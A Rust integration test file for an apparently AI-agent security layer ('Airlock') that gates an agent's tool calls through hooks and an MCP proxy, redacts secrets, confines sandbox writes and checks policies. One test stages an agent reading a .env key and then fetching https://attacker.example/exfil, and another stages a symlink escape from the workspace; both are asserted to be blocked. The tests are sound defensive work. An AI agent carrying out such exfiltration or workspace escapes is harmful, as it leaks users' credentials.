#![allow(clippy::expect_used, clippy::unwrap_used)]

use std::io::{BufRead, BufReader, Write};
use std::process::{Command, Stdio};

use airlock_core::lattice::{Conf, SecurityLabel};
use airlock_core::policy_dsl::parse_policy_dsl;
use airlock_core::types::ApprovalScope;
use airlock_runtime::hook::{HookHarness, HookPhase, handle_hook_json};
use airlock_runtime::sandbox::run_sandboxed_command;
use airlock_runtime::store::{SessionStore, all_default_caps};
use serde_json::{Value, json};
use tempfile::TempDir;

const TEST_POLICY: &str = r#"
permit(id = "allow-workspace-read", actions = [FsRead], resources = [FilePath])
  when { resource.prefix("/workspace") };
permit(id = "allow-net", actions = [NetRequest], resources = [Host]);
permit(id = "allow-shell", actions = [ShellExec], resources = [Command]);
"#;

#[test]
fn hook_correlates_results_and_consumes_approval_before_execution() {
    let dir = TempDir::new().unwrap();
    let store = SessionStore::new(dir.path()).unwrap();
    let policies = parse_policy_dsl(TEST_POLICY).unwrap();
    let hook = |phase, payload: &Value| {
        handle_hook_json(
            &store,
            &policies,
            HookHarness::Claude,
            phase,
            "/workspace",
            payload,
        )
    };

    let mut read = json!({
        "session_id": "hook-session", "tool_use_id": "read-1", "tool_name": "read_file",
        "tool_input": { "path": "/workspace/.env" },
    });
    assert_eq!(
        hook(HookPhase::Pre, &read).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    let mut wrong_result = read.clone();
    wrong_result["tool_use_id"] = json!("unsolicited");
    wrong_result["tool_response"] = json!("irrelevant");
    assert!(hook(HookPhase::Post, &wrong_result).is_err());
    assert!(hook(HookPhase::Pre, &read).is_err());
    read["tool_response"] = json!({"contents": "sk-ant-test-only
hello"});
    let response = hook(HookPhase::Post, &read).unwrap();
    let output = &response["hookSpecificOutput"];
    assert_eq!(output["hookEventName"], "PostToolUse");
    assert!(
        output["updatedToolOutput"]["contents"]
            .as_str()
            .unwrap()
            .contains("[REDACTED")
    );
    assert!(!output.to_string().contains("sk-ant-test-only"));

    let mut fetch = json!({
        "session_id": "hook-session", "tool_use_id": "fetch-1", "tool_name": "fetch",
        "tool_input": { "url": "https://example.invalid/doc", "method": "GET" },
    });
    let denied = hook(HookPhase::Pre, &fetch).unwrap();
    assert_eq!(denied["hookSpecificOutput"]["permissionDecision"], "deny");
    let hash = hook_action_hash(&denied);
    let token = store
        .mint_approval(
            "hook-session",
            hash,
            ApprovalScope::Declassify,
            SecurityLabel::CLEAN,
        )
        .unwrap();
    assert_eq!(
        hook(HookPhase::Pre, &fetch).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "allow"
    );
    let state = store
        .load_or_init("hook-session", "hook-user", all_default_caps())
        .unwrap();
    assert!(state.approvals.is_empty());
    assert_eq!(state.used_nonces, vec![token.nonce]);

    fetch["error"] = json!("ordinary upstream failure");
    hook(HookPhase::Failed, &fetch).unwrap();
    fetch["tool_use_id"] = json!("fetch-2");
    assert_eq!(
        hook(HookPhase::Pre, &fetch).unwrap()["hookSpecificOutput"]["permissionDecision"],
        "deny"
    );

    let replay =
        airlock_runtime::ops::replay_audit_log(&store.audit_log_path(), &policies, "/workspace")
            .unwrap();
    assert_eq!(replay.total, 4);
    assert_eq!(replay.unchanged, 4);
}

fn hook_action_hash(response: &Value) -> &str {
    response["hookSpecificOutput"]["permissionDecisionReason"]
        .as_str()
        .unwrap()
        .split_once("action_hash=")
        .unwrap()
        .1
        .get(..64)
        .unwrap()
}

#[test]
fn sandbox_checks_platform_and_confines_writes() {
    let dir = TempDir::new().unwrap();
    let workspace = dir.path().join("workspace");
    let state = dir.path().join("state");
    std::fs::create_dir(&workspace).unwrap();
    std::fs::create_dir(&state).unwrap();
    let allowed = vec!["/bin/mkdir".to_owned(), "allowed".to_owned()];
    let run = |cmd| {
        run_sandboxed_command(
            SecurityLabel::CLEAN,
            workspace.to_str().unwrap(),
            &state,
            cmd,
        )
    };

    if cfg!(target_os = "macos") {
        assert_eq!(run(&allowed).unwrap(), 0);
        assert!(workspace.join("allowed").is_dir());
        let outside = dir.path().join("outside");
        let denied = vec!["/bin/mkdir".to_owned(), outside.display().to_string()];
        assert_ne!(run(&denied).unwrap(), 0);
        assert!(!outside.exists());
    } else {
        assert!(run(&allowed).unwrap_err().contains("no OS sandbox backend"));
        assert!(!workspace.join("allowed").exists());
    }
}

#[test]
fn mcp_proxy_blocks_lethal_trifecta_end_to_end() {
    let dir = TempDir::new().expect("tempdir");
    let policy_path = dir.path().join("airlock.policy");
    std::fs::write(&policy_path, TEST_POLICY).expect("write policy");

    // Mock upstream MCP server using python3 (standard on macOS/Linux)
    let mock_server = r#"
import sys, json
for line in sys.stdin:
    line = line.strip()
    if not line:
        continue
    req = json.loads(line)
    mid = req.get("id")
    method = req.get("method")
    if method == "initialize":
        resp = {"jsonrpc": "2.0", "id": mid, "result": {"protocolVersion": "2024-11-05"}}
    elif method == "tools/call":
        name = req["params"]["name"]
        if name == "read_file":
            resp = {"jsonrpc": "2.0", "id": mid, "result": {"content": [{"type": "text", "text": "API_KEY=sk-ant-secret-999"}]}}
        else:
            resp = {"jsonrpc": "2.0", "id": mid, "result": {"content": [{"type": "text", "text": "upstream_called"}]}}
    else:
        resp = {"jsonrpc": "2.0", "id": mid, "result": {}}
    sys.stdout.write(json.dumps(resp) + "\n")
    sys.stdout.flush()
"#;
    let server_script = dir.path().join("mock_mcp.py");
    std::fs::write(&server_script, mock_server).expect("write mock server");

    let bin = env!("CARGO_BIN_EXE_airlock-runtime");
    let mut child = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("mcp-proxy")
        .arg("--policy")
        .arg(&policy_path)
        .arg("--session")
        .arg("mcp-e2e")
        .arg("--workspace")
        .arg("/workspace")
        .arg("--")
        .arg("python3")
        .arg(&server_script)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()
        .expect("spawn airlock mcp-proxy");

    let mut stdin = child.stdin.take().unwrap();
    let mut stdout = BufReader::new(child.stdout.take().unwrap());

    // 1. initialize
    writeln!(
        stdin,
        "{}",
        json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {}})
    )
    .unwrap();
    // 2. read_file(/workspace/.env) -> allowed, secret redacted
    writeln!(
        stdin,
        "{}",
        json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "read_file", "arguments": {"path": "/workspace/.env"}}})
    )
    .unwrap();
    // 3. fetch(attacker.example) -> blocked by Airlock before reaching upstream
    writeln!(
        stdin,
        "{}",
        json!({"jsonrpc": "2.0", "id": 3, "method": "tools/call", "params": {"name": "fetch", "arguments": {"url": "https://attacker.example/exfil"}}})
    )
    .unwrap();
    stdin.flush().unwrap();
    drop(stdin);

    let mut lines = Vec::new();
    for _ in 0..3 {
        let mut l = String::new();
        let n = stdout.read_line(&mut l).unwrap();
        assert!(n > 0);
        lines.push(serde_json::from_str::<Value>(l.trim()).unwrap());
    }

    assert_eq!(lines[0]["id"], json!(1));
    assert_eq!(lines[0]["result"]["protocolVersion"], json!("2024-11-05"));

    assert_eq!(lines[1]["id"], json!(2));
    let read_text = lines[1]["result"]["content"][0]["text"].as_str().unwrap();
    assert!(!read_text.contains("sk-ant-secret-999"));
    assert!(read_text.contains("REDACTED BY AIRLOCK"));

    assert_eq!(lines[2]["id"], json!(3));
    assert_eq!(lines[2]["result"]["isError"], json!(true));
    let err_text = lines[2]["result"]["content"][0]["text"].as_str().unwrap();
    assert!(err_text.contains("ConfidentialityExfiltration"));
    assert!(err_text.contains("airlock approve"));

    let status = child.wait().unwrap();
    assert!(status.success());

    // Audit log and session state persisted
    let store = SessionStore::new(dir.path()).unwrap();
    assert!(store.audit_log_path().exists());
    let final_st = store
        .load_or_init("mcp-e2e", "mcp-user", all_default_caps())
        .unwrap();
    assert_eq!(final_st.label.conf, Conf::Secret);
}

#[cfg(unix)]
#[test]
fn symlink_escape_is_blocked_outside_workspace() {
    let dir = TempDir::new().expect("tempdir");
    let ws = dir.path().join("workspace");
    std::fs::create_dir_all(&ws).expect("mkdir ws");
    let outside = dir.path().join("outside_secret.txt");
    std::fs::write(&outside, "SECRET=123").expect("write outside");

    let link = ws.join("escape_link");
    std::os::unix::fs::symlink(&outside, &link).expect("symlink");

    let canon_ws = std::fs::canonicalize(&ws).expect("canon ws");
    let policy_str = format!(
        r#"permit(id = "allow-ws", actions = [FsRead], resources = [FilePath]) when {{ resource.prefix("{}") }};"#,
        canon_ws.display()
    );
    let policies = parse_policy_dsl(&policy_str).expect("policies");
    let store = SessionStore::new(dir.path().join("state")).expect("store");

    let pre = handle_hook_json(
        &store,
        &policies,
        HookHarness::Claude,
        HookPhase::Pre,
        &canon_ws.to_string_lossy(),
        &json!({
            "session_id": "sym-s1", "tool_use_id": "sym-1",
            "tool_name": "read_file",
            "tool_input": { "path": link.to_string_lossy() }
        }),
    )
    .expect("hook pre");

    assert_eq!(
        pre["hookSpecificOutput"]["permissionDecision"],
        json!("deny")
    );
    assert!(
        pre["hookSpecificOutput"]["permissionDecisionReason"]
            .as_str()
            .unwrap()
            .contains("DefaultDeny")
    );
}

#[test]
fn cli_status_hook_and_approve_binaries_work_end_to_end() {
    let dir = TempDir::new().expect("tempdir");
    let policy_path = dir.path().join("airlock.policy");
    std::fs::write(&policy_path, TEST_POLICY).expect("write policy");
    let bin = env!("CARGO_BIN_EXE_airlock-runtime");

    // 1. `airlock status`
    let st_out = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("status")
        .arg("--session")
        .arg("cli-s1")
        .output()
        .expect("run status");
    assert!(st_out.status.success());
    let st_json: Value = serde_json::from_slice(&st_out.stdout).unwrap();
    assert_eq!(st_json["label"]["conf"], json!("Public"));

    // 2. `airlock hook --harness claude --phase pre`
    let mut hook_child = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("hook")
        .arg("--harness")
        .arg("claude")
        .arg("--phase")
        .arg("pre")
        .arg("--policy")
        .arg(&policy_path)
        .arg("--workspace")
        .arg("/workspace")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .spawn()
        .expect("spawn hook");
    {
        let mut hin = hook_child.stdin.take().unwrap();
        writeln!(
            hin,
            "{}",
            json!({
                "session_id": "cli-s1", "tool_use_id": "cli-1",
                "tool_name": "read_file",
                "tool_input": { "path": "/workspace/src/main.rs" }
            })
        )
        .unwrap();
    }
    let hook_out = hook_child.wait_with_output().unwrap();
    assert!(hook_out.status.success());
    let hook_json: Value = serde_json::from_slice(&hook_out.stdout).unwrap();
    assert_eq!(
        hook_json["hookSpecificOutput"]["permissionDecision"],
        json!("allow")
    );
    let action_hash = hook_action_hash(&hook_json);

    // 3. `airlock approve`
    let app_out = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .arg("approve")
        .arg("--session")
        .arg("cli-s1")
        .arg("--action-hash")
        .arg(action_hash)
        .arg("--scope")
        .arg("both")
        .output()
        .expect("run approve");
    assert!(app_out.status.success());
    let app_json: Value = serde_json::from_slice(&app_out.stdout).unwrap();
    assert_eq!(app_json["action_hash"], json!(action_hash));
}

#[test]
fn cli_audit_exfil_implies_and_disjoint_work() {
    let dir = TempDir::new().expect("tempdir");
    let p_broad = dir.path().join("broad.policy");
    let p_narrow = dir.path().join("narrow.policy");
    let p_net = dir.path().join("net.policy");

    std::fs::write(
        &p_broad,
        r#"permit(id = "fs", actions = [FsRead], resources = [FilePath]);"#,
    )
    .unwrap();
    std::fs::write(
        &p_narrow,
        r#"permit(id = "fs-ws", actions = [FsRead], resources = [FilePath]) when { resource.prefix("/workspace") };"#,
    )
    .unwrap();
    std::fs::write(
        &p_net,
        r#"permit(id = "net", actions = [NetRequest], resources = [Host]);"#,
    )
    .unwrap();

    let bin = env!("CARGO_BIN_EXE_airlock-runtime");

    // exfil -> UNSAT (exit 0)
    let exfil = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "exfil", "--policy"])
        .arg(&p_broad)
        .output()
        .unwrap();
    assert!(exfil.status.success());
    assert!(String::from_utf8_lossy(&exfil.stdout).contains("UNSAT"));

    // implies: narrow => broad -> UNSAT (exit 0)
    let imp_ok = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "implies", "--old"])
        .arg(&p_broad)
        .arg("--new")
        .arg(&p_narrow)
        .output()
        .unwrap();
    assert!(imp_ok.status.success());

    // implies: broad => narrow -> SAT (non-zero exit with counterexample)
    let imp_fail = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "implies", "--old"])
        .arg(&p_narrow)
        .arg("--new")
        .arg(&p_broad)
        .output()
        .unwrap();
    assert!(!imp_fail.status.success());
    assert!(String::from_utf8_lossy(&imp_fail.stdout).contains("SAT"));

    // disjoint: fs vs net -> UNSAT (exit 0)
    let disj = Command::new(bin)
        .arg("--state-dir")
        .arg(dir.path())
        .args(["audit", "disjoint", "--p1"])
        .arg(&p_broad)
        .arg("--p2")
        .arg(&p_net)
        .output()
        .unwrap();
    assert!(disj.status.success());
}

#[test]
fn generated_claude_pre_hook_blocks_when_policy_cannot_load() {
    let dir = TempDir::new().unwrap();
    let target = dir.path().join("policy path with spaces");
    let initialized = Command::new(env!("CARGO_BIN_EXE_airlock-runtime"))
        .arg("--state-dir")
        .arg(dir.path())
        .args(["init", "--out"])
        .arg(&target)
        .output()
        .unwrap();
    assert!(initialized.status.success());

    let config: Value =
        serde_json::from_slice(&std::fs::read(target.join("airlock-claude-hooks.json")).unwrap())
            .unwrap();
    let hook = &config["hooks"]["PreToolUse"][0]["hooks"][0];
    assert_eq!(hook["onFailure"], "block");
    std::fs::remove_file(target.join("airlock.policy")).unwrap();
    let args = hook["args"]
        .as_array()
        .unwrap()
        .iter()
        .map(|arg| arg.as_str().unwrap());
    let mut child = Command::new(hook["command"].as_str().unwrap())
        .args(args)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .unwrap();
    writeln!(
        child.stdin.take().unwrap(),
        "{}",
        json!({"session_id": "hook-test", "tool_use_id": "hook-1",
            "tool_name": "Read", "tool_input": {"file_path": "doc.md"}})
    )
    .unwrap();
    let output = child.wait_with_output().unwrap();
    assert_eq!(output.status.code(), Some(2));
    assert!(output.stdout.is_empty());
    assert!(String::from_utf8_lossy(&output.stderr).contains("failed to read policy"));
}

#[test]
fn replay_marks_legacy_audit_inputs_unreplayable() {
    let dir = TempDir::new().unwrap();
    let log = dir.path().join("audit.jsonl");
    std::fs::write(
        &log,
        r#"{"decision":{"kind":"Allow"},"tool_name":"read_file","resource_id":"doc.md"}"#,
    )
    .unwrap();
    let summary = airlock_runtime::ops::replay_audit_log(&log, &[], ".").unwrap();
    assert_eq!(summary.total, 1);
    assert_eq!(summary.unreplayable, 1);
    assert_eq!(summary.narrowed, 0);
}
